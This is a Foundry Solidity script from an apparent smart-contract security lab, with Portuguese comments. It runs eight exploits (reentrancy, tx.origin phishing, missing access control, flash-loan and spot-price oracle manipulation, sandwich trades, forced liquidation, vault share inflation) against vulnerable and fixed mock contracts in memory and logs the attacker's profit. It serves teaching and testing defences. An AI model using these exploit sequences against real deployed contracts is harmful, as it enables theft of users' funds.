// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Script, console2} from "forge-std/Script.sol";
import {MockERC20} from "../src/mocks/MockERC20.sol";
import {SimpleAMM} from "../src/mocks/SimpleAMM.sol";
import {SimpleFlashLender} from "../src/mocks/SimpleFlashLender.sol";
import {ExternalPriceOracle} from "../src/mocks/ExternalPriceOracle.sol";
import {ReentrancyVault} from "../src/vulnerable/ReentrancyVault.sol";
import {TxOriginWallet} from "../src/vulnerable/TxOriginWallet.sol";
import {UnprotectedTreasury} from "../src/vulnerable/UnprotectedTreasury.sol";
import {LendingPoolVulnerable} from "../src/vulnerable/LendingPoolVulnerable.sol";
import {ReentrancyVaultFixed} from "../src/fixed/ReentrancyVaultFixed.sol";
import {TxOriginWalletFixed} from "../src/fixed/TxOriginWalletFixed.sol";
import {UnprotectedTreasuryFixed} from "../src/fixed/UnprotectedTreasuryFixed.sol";
import {LendingPoolFixed} from "../src/fixed/LendingPoolFixed.sol";
import {ReentrancyAttacker} from "../src/exploits/ReentrancyAttacker.sol";
import {PhishingAttacker} from "../src/exploits/PhishingAttacker.sol";
import {FlashLoanOracleAttacker, ILendingPoolLike} from "../src/exploits/FlashLoanOracleAttacker.sol";
import {MiniLendOracleAttacker, IRouterLike, ILendLike} from "../src/exploits/MiniLendOracleAttacker.sol";
import {MiniSwapFactory} from "../src/protocol/MiniSwapFactory.sol";
import {MiniSwapPair} from "../src/protocol/MiniSwapPair.sol";
import {MiniSwapRouter, MiniSwapRouterVulnerable} from "../src/protocol/MiniSwapRouter.sol";
import {MiniLend} from "../src/protocol/MiniLend.sol";
import {SpotPriceSource, TwapPriceSource} from "../src/protocol/PriceSources.sol";
import {MiniVaultVulnerable, MiniVaultFixed} from "../src/protocol/MiniVault.sol";

/// @notice Campanha antes/depois: roda os 8 ataques do laboratório contra a suíte
///         VULNERÁVEL e depois contra a PROTEGIDA, tudo em memória (nenhuma transação
///         é enviada a uma chain), e imprime uma linha por resultado:
///         CAMP|<ataque>|<suite>|<ativo>|<lucro do atacante em milésimos de unidade>
///         Quem formata a tabela é o lab/campaign.sh.
///         Uso: forge script script/Campaign.s.sol --sig "run(uint256)" <SCALE>
///         SCALE multiplica todo o TVL e o capital do atacante.
contract Campaign is Script {
    uint256 internal constant UNIT = 1e18;
    uint256 internal constant MILLI = 1e15; // saída em milésimos de unidade

    function run(uint256 scale) external {
        require(scale >= 1 && scale <= 1_000_000, "SCALE entre 1 e 1000000");
        _round(false, scale);
        _round(true, scale);
    }

    function _round(bool prot, uint256 scale) internal {
        _emit("reentrancia", prot, "ETH", _reentrancy(prot, scale));
        _emit("tx_origin", prot, "ETH", _txOrigin(prot, scale));
        _emit("controle_acesso", prot, "ETH", _treasury(prot, scale));
        _emit("flashloan_oraculo", prot, "TKN", _flashOracle(prot, scale));
        _round2(prot, scale);
    }

    function _round2(bool prot, uint256 scale) internal {
        _emit("sanduiche", prot, "TKN", _sandwich(prot, scale));
        _emit("minilend_oraculo", prot, "TKN", _miniLendOracle(prot, scale));
        _emit("liquidacao_abusiva", prot, "TKN", _liquidation(prot, scale));
        _emit("inflacao_vault", prot, "TKN", _vaultInflation(prot, scale));
    }

    function _emit(string memory id, bool prot, string memory asset, uint256 profit) internal pure {
        console2.log(
            string.concat("CAMP|", id, "|", prot ? "protegida" : "vulneravel", "|", asset, "|"), profit / MILLI
        );
    }

    function _addr(string memory name) internal pure returns (address) {
        return address(uint160(uint256(keccak256(bytes(name)))));
    }

    /// @dev lucro líquido do atacante (0 se houve prejuízo)
    function _net(uint256 got, uint256 spent) internal pure returns (uint256) {
        return got > spent ? got - spent : 0;
    }

    // ------------------------------------------------------------ Smart Contracts

    function _reentrancy(bool prot, uint256 scale) internal returns (uint256) {
        address alice = _addr("alice");
        address eve = _addr("eve");
        address vault = prot ? address(new ReentrancyVaultFixed()) : address(new ReentrancyVault());
        vm.deal(alice, 5 * scale * UNIT);
        vm.prank(alice);
        (bool ok,) = vault.call{value: 5 * scale * UNIT}(abi.encodeWithSignature("deposit()"));
        require(ok, "deposito da vitima");

        ReentrancyAttacker atk = new ReentrancyAttacker(vault);
        vm.deal(eve, scale * UNIT);
        vm.prank(eve);
        atk.attack{value: scale * UNIT}();
        return _net(atk.stolenBalance(), scale * UNIT);
    }

    function _txOrigin(bool prot, uint256 scale) internal returns (uint256) {
        address victim = _addr("victim");
        address payable thief = payable(_addr("thief"));
        vm.deal(victim, 10 * scale * UNIT);
        vm.prank(victim);
        address wallet = prot
            ? address(new TxOriginWalletFixed{value: 10 * scale * UNIT}())
            : address(new TxOriginWallet{value: 10 * scale * UNIT}());
        uint256 before = thief.balance;
        PhishingAttacker bait = new PhishingAttacker(wallet, thief);
        vm.prank(victim, victim);
        try bait.claimReward() {} catch {}
        return thief.balance - before;
    }

    function _treasury(bool prot, uint256 scale) internal returns (uint256) {
        address owner = _addr("owner");
        address eve = _addr("eve");
        vm.deal(owner, 20 * scale * UNIT);
        vm.prank(owner);
        address t = prot
            ? address(new UnprotectedTreasuryFixed{value: 20 * scale * UNIT}())
            : address(new UnprotectedTreasury{value: 20 * scale * UNIT}());
        uint256 before = eve.balance;
        vm.prank(eve);
        (bool ok,) = t.call(abi.encodeWithSignature("withdrawAll()"));
        ok; // revert esperado na versão protegida
        return eve.balance - before;
    }

    // ------------------------------------------------------------ DeFi

    function _flashOracle(bool prot, uint256 scale) internal returns (uint256) {
        address beneficiary = _addr("beneficiary");
        MockERC20 a = new MockERC20("Token A", "TKA");
        MockERC20 b = new MockERC20("Token B", "TKB");
        SimpleAMM amm = new SimpleAMM(a, b);
        uint256 reserve = 100_000 * scale * UNIT;
        address lp = _addr("lp");
        a.mint(lp, reserve);
        b.mint(lp, reserve);
        vm.startPrank(lp);
        a.approve(address(amm), reserve);
        b.approve(address(amm), reserve);
        amm.addLiquidity(reserve, reserve);
        vm.stopPrank();

        SimpleFlashLender lender = new SimpleFlashLender(a, 0);
        a.mint(address(lender), 200_000 * scale * UNIT);

        address pool;
        if (prot) {
            pool = address(new LendingPoolFixed(b, a, new ExternalPriceOracle(1e18)));
        } else {
            pool = address(new LendingPoolVulnerable(b, a, amm));
        }
        a.mint(pool, 50_000 * scale * UNIT);

        FlashLoanOracleAttacker atk =
            new FlashLoanOracleAttacker(a, b, amm, lender, ILendingPoolLike(pool), beneficiary);
        try atk.attack(20_000 * scale * UNIT) {} catch {}
        return a.balanceOf(beneficiary);
    }

    // ------------------------------------------------------------ Protocolo MiniSwap / MiniLend

    struct Proto {
        MockERC20 a;
        MockERC20 b;
        MiniSwapPair pair;
        MiniSwapRouter routerFixed;
        MiniSwapRouterVulnerable routerVuln;
    }

    function _proto(uint256 scale) internal returns (Proto memory p) {
        vm.warp(1_000_000);
        p.a = new MockERC20("Token A", "TKA");
        p.b = new MockERC20("Token B", "TKB");
        MiniSwapFactory factory = new MiniSwapFactory();
        p.pair = factory.createPair(address(p.a), address(p.b));
        p.routerFixed = new MiniSwapRouter(factory);
        p.routerVuln = new MiniSwapRouterVulnerable(factory);

        address lp = _addr("lp");
        uint256 reserve = 100_000 * scale * UNIT;
        p.a.mint(lp, reserve);
        p.b.mint(lp, reserve);
        vm.startPrank(lp);
        p.a.approve(address(p.routerFixed), type(uint256).max);
        p.b.approve(address(p.routerFixed), type(uint256).max);
        p.routerFixed.addLiquidity(address(p.a), address(p.b), reserve, reserve, lp);
        vm.stopPrank();
    }

    function _fund(Proto memory p, address who, uint256 amtA, uint256 amtB) internal {
        if (amtA > 0) p.a.mint(who, amtA);
        if (amtB > 0) p.b.mint(who, amtB);
        vm.startPrank(who);
        p.a.approve(address(p.routerFixed), type(uint256).max);
        p.b.approve(address(p.routerFixed), type(uint256).max);
        p.a.approve(address(p.routerVuln), type(uint256).max);
        p.b.approve(address(p.routerVuln), type(uint256).max);
        vm.stopPrank();
    }

    function _sandwich(bool prot, uint256 scale) internal returns (uint256) {
        Proto memory p = _proto(scale);
        address victim = _addr("victim");
        address eve = _addr("eve");
        uint256 victimIn = 10_000 * scale * UNIT;
        uint256 eveCap = 40_000 * scale * UNIT;
        _fund(p, victim, victimIn, 0);
        _fund(p, eve, eveCap, 0);

        // A vítima usa o roteador do respectivo cenário e confia em 2% de slippage.
        uint256 quoted = p.routerFixed.quote(address(p.a), address(p.b), victimIn);
        uint256 minOut = (quoted * 98) / 100;

        vm.prank(eve); // front-run (o atacante nunca pede proteção)
        p.routerVuln.swapExactTokensForTokens(eveCap, 0, address(p.a), address(p.b), eve, block.timestamp);

        vm.prank(victim);
        if (prot) {
            try p.routerFixed
                .swapExactTokensForTokens(victimIn, minOut, address(p.a), address(p.b), victim, block.timestamp) {}
                catch {}
        } else {
            p.routerVuln.swapExactTokensForTokens(victimIn, minOut, address(p.a), address(p.b), victim, block.timestamp);
        }

        uint256 eveB = p.b.balanceOf(eve); // back-run
        vm.prank(eve);
        p.routerVuln.swapExactTokensForTokens(eveB, 0, address(p.b), address(p.a), eve, block.timestamp);
        return _net(p.a.balanceOf(eve), eveCap);
    }

    function _lend(Proto memory p, bool prot, uint256 scale) internal returns (MiniLend lend) {
        lend = prot
            ? new MiniLend(p.b, p.a, new TwapPriceSource(p.pair, address(p.b), 5 minutes), 5_000)
            : new MiniLend(p.b, p.a, new SpotPriceSource(p.pair, address(p.b)), 10_000);
        address supplier = _addr("supplier");
        p.a.mint(supplier, 300_000 * scale * UNIT);
        vm.startPrank(supplier);
        p.a.approve(address(lend), type(uint256).max);
        lend.supply(300_000 * scale * UNIT);
        vm.stopPrank();
        vm.warp(block.timestamp + 1 hours); // histórico de preço para o TWAP
    }

    function _miniLendOracle(bool prot, uint256 scale) internal returns (uint256) {
        Proto memory p = _proto(scale);
        MiniLend lend = _lend(p, prot, scale);
        SimpleFlashLender flash = new SimpleFlashLender(p.a, 0);
        p.a.mint(address(flash), 500_000 * scale * UNIT);

        address eve = _addr("eve");
        MiniLendOracleAttacker atk = new MiniLendOracleAttacker(
            p.a, p.b, IRouterLike(address(p.routerVuln)), flash, ILendLike(address(lend)), eve
        );
        vm.prank(eve);
        try atk.attack(100_000 * scale * UNIT) {} catch {}
        return p.a.balanceOf(eve);
    }

    function _liquidation(bool prot, uint256 scale) internal returns (uint256) {
        Proto memory p = _proto(scale);
        MiniLend lend = _lend(p, prot, scale);
        address victim = _addr("victim");
        address eve = _addr("eve");

        uint256 coll = 10_000 * scale * UNIT;
        uint256 debt = 7_000 * scale * UNIT; // 70% do colateral: saudável
        p.b.mint(victim, coll);
        vm.startPrank(victim);
        p.b.approve(address(lend), type(uint256).max);
        lend.depositCollateral(coll);
        lend.borrow(debt);
        vm.stopPrank();

        // o atacante derruba o preço spot do colateral vendendo muito tokenB
        uint256 dump = 100_000 * scale * UNIT;
        _fund(p, eve, 0, dump);
        vm.startPrank(eve);
        p.routerVuln.swapExactTokensForTokens(dump, 0, address(p.b), address(p.a), eve, block.timestamp);
        p.a.approve(address(lend), type(uint256).max);
        uint256 seized;
        try lend.liquidate(victim, debt) returns (uint256 s) {
            seized = s;
        } catch {}
        vm.stopPrank();
        // ganho do atacante = colateral tomado (valor real 1:1) menos a dívida paga
        return _net(seized, seized == 0 ? 0 : debt);
    }

    function _vaultInflation(bool prot, uint256 scale) internal returns (uint256) {
        MockERC20 t = new MockERC20("Token", "TKN");
        address eve = _addr("eve");
        address victim = _addr("victim");
        uint256 donation = 10_000 * scale * UNIT;
        uint256 victimDep = 10_000 * scale * UNIT;
        t.mint(eve, donation + 1);
        t.mint(victim, victimDep);

        address v = prot ? address(new MiniVaultFixed(t)) : address(new MiniVaultVulnerable(t));
        vm.startPrank(eve);
        t.approve(v, type(uint256).max);
        MiniVaultVulnerable(v).deposit(1, eve);
        t.transfer(v, donation);
        vm.stopPrank();

        vm.startPrank(victim);
        t.approve(v, type(uint256).max);
        try MiniVaultVulnerable(v).deposit(victimDep, victim) {} catch {}
        vm.stopPrank();

        uint256 shares = MiniVaultVulnerable(v).balanceOf(eve);
        vm.prank(eve);
        MiniVaultVulnerable(v).redeem(shares, eve, eve);
        return _net(t.balanceOf(eve), donation + 1);
    }
}
